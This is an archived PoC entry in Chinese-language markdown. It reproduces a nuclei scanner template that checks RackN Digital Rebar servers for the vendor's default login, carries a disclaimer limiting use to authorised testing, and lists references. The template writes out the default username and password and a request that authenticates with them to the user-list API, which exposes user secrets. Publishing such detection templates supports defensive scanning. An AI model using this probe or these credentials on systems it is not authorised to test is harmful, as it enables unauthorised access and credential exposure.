---
title: 'digitalrebar-default-login: RackN Digital Rebar Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: RackN Digital Rebar
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/digitalrebar/digitalrebar-default-login.yaml
biupoc_url: https://poc.biu.life/ti/NWHHB9_9dBzgX12z7bPhLh5I7ll1mHeIBAbmutJjb4kvabrMRhjDciJMWY__sAoszmcTUD61HOVnB6OCW_P4Nq-zENXpvTUrgg
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/3780
- https://portal.rackn.io/
- https://rackn.gitlab.io/docs/dev/getting-started/post-install/
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/digitalrebar-default-login.yaml
- https://docs.rackn.io/stable/resources/kb/kb-00009/
- https://rackn.com/platform/digital-rebar/
- https://docs.rackn.io/stable/home/
- https://docs.rackn.io/v4.13.4/operators/endpoint/cli/
- https://github.com/digitalrebar/provision/blob/v4/doc/quickstart.rst
---

# digitalrebar-default-login: RackN Digital Rebar Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NWHHB9_9dBzgX12z7bPhLh5I7ll1mHeIBAbmutJjb4kvabrMRhjDciJMWY__sAoszmcTUD61HOVnB6OCW_P4Nq-zENXpvTUrgg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：RackN Digital Rebar
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A RackN Digital Rebar default login was discovered.

## PoC

```yaml
id: digitalrebar-default-login

info:
  name: RackN Digital Rebar Default Login
  author: c-sh0
  severity: high
  description: A RackN Digital Rebar default login was discovered.
  reference:
    - https://docs.rackn.io/en/latest/doc/faq-troubleshooting.html?#what-are-the-default-passwords
    - https://rackn.com/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: rackn,digitalrebar,default-login,vuln

http:
  - raw:
      - |
        GET /api/v3/users HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - rocketskates
      password:
        - r0cketsk8ts
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: regex
        part: header
        regex:
          - '(?i)(X-Drp-)'

      - type: word
        part: body
        words:
          - 'Name'
          - 'Secret'
        condition: and
# digest: 4a0a0047304502210098edc0b533836fed6ceb4e45ecdca8b24be9dd76a847726b24596fef492d513d022042dd6b846a392ac70930a0b8830489313abe8a292a64e378f97394478e525474:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_digitalrebar-default-login-rackn-digital-rebar-default-login.yaml`](../../pocs/2025/2025_digitalrebar-default-login-rackn-digital-rebar-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/digitalrebar/digitalrebar-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/3780
- https://portal.rackn.io/
- https://rackn.gitlab.io/docs/dev/getting-started/post-install/
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/digitalrebar-default-login.yaml
- https://docs.rackn.io/stable/resources/kb/kb-00009/
- https://rackn.com/platform/digital-rebar/
- https://docs.rackn.io/stable/home/
- https://docs.rackn.io/v4.13.4/operators/endpoint/cli/
- https://github.com/digitalrebar/provision/blob/v4/doc/quickstart.rst
